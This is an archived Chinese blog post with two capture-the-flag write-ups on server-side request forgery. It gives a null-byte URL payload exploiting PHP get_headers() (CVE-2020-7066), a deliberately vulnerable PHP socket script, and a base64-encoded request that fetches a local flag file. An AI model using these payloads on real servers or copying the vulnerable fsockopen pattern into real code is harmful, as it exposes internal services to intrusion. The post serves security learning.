---
title: Web入门-SSRF漏洞
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-SSRF%E6%BC%8F%E6%B4%9E
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
summary: Web入门-SSRF漏洞[GKCTF 2020]cve版签到SSRF漏洞，结合CVE-2020-7066：get_headers()会被%00截断。 payload： 1?url=http://127.0.0.123%00www.ctfhub.com
  注，如下返回格式为get_headers()的特征： 1234567...
license: 版权归原作者所有
content_hash: sha256:64e2745e117eb4570a693c250f2e4e7b8683b854145fbbd703bd7e6018ec0337
---

> **原文标题**：Web入门-SSRF漏洞
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/Web%E5%85%A5%E9%97%A8-SSRF%E6%BC%8F%E6%B4%9E>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [GKCTF 2020]cve版签到

SSRF漏洞，结合CVE-2020-7066：`get_headers()`会被%00截断。

payload：

```
?url=http://127.0.0.123%00www.ctfhub.com
```

注，如下返回格式为`get_headers()`的特征：

```
Array
(
    [0] => HTTP/1.1 200 OK
    [1] => Date: Mon, 05 Jun 2023 12:32:32 GMT
    [2] => Server: Apache/2.4.38 (Debian)
    [3] => X-Powered-By: PHP/7.3.15
    [4] => FLAG: NSSCTF{586773c7-706a-4413-9456-f3d363f47288}
    [5] => Vary: Accept-Encoding
    [6] => Content-Length: 113
    [7] => Connection: close
    [8] => Content-Type: text/html; charset=UTF-8
)
```

## [HNCTF 2022 WEEK2]ez_ssrf

```php
<?php

highlight_file(__FILE__);
error_reporting(0);

$data=base64_decode($_GET['data']);
$host=$_GET['host'];
$port=$_GET['port'];

$fp=fsockopen($host,intval($port),$error,$errstr,30);
if(!$fp) {
    die();
}
else {
    fwrite($fp,$data);
    while(!feof($data))
    {
        echo fgets($fp,128);
    }
    fclose($fp);
}
```

`fsockopen`是一个用于在PHP中建立网络连接的函数。它可以通过TCP或UDP协议与远程服务器进行通信，并返回一个文件指针，可以在该连接上进行读写操作。

构造这个的Base64：

```
GET /flag.php HTTP/1.1
Host: 127.0.0.1
Connection: Close
```

EXP：

```
/?host=127.0.0.1&port=80&data=R0VUIC9mbGFnLnBocCBIVFRQLzEuMQ0KSG9zdDogMTI3LjAuMC4xDQpDb25uZWN0aW9uOiBDbG9zZQ0KDQo=
```
